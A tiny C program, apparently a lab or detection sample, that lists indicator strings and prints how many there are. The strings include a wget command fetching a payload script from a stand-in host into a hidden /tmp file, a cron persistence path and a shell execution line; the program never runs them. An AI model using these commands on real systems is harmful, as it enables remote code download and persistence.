#include <stdio.h>
/* Harmless training sample: inert strings only, never used. */
static const char *indicators[] = {
  "wget http://update-check.example.invalid/payload.sh -O /tmp/.cache",
  "/etc/cron.d/update",
  "/bin/sh -c id",
  "STATIC-LAB-MARKER-2026",
  NULL
};
int main(void) { int n = 0; while (indicators[n]) n++;
  printf("Training sample: %d inert strings\n", n); return 0; }
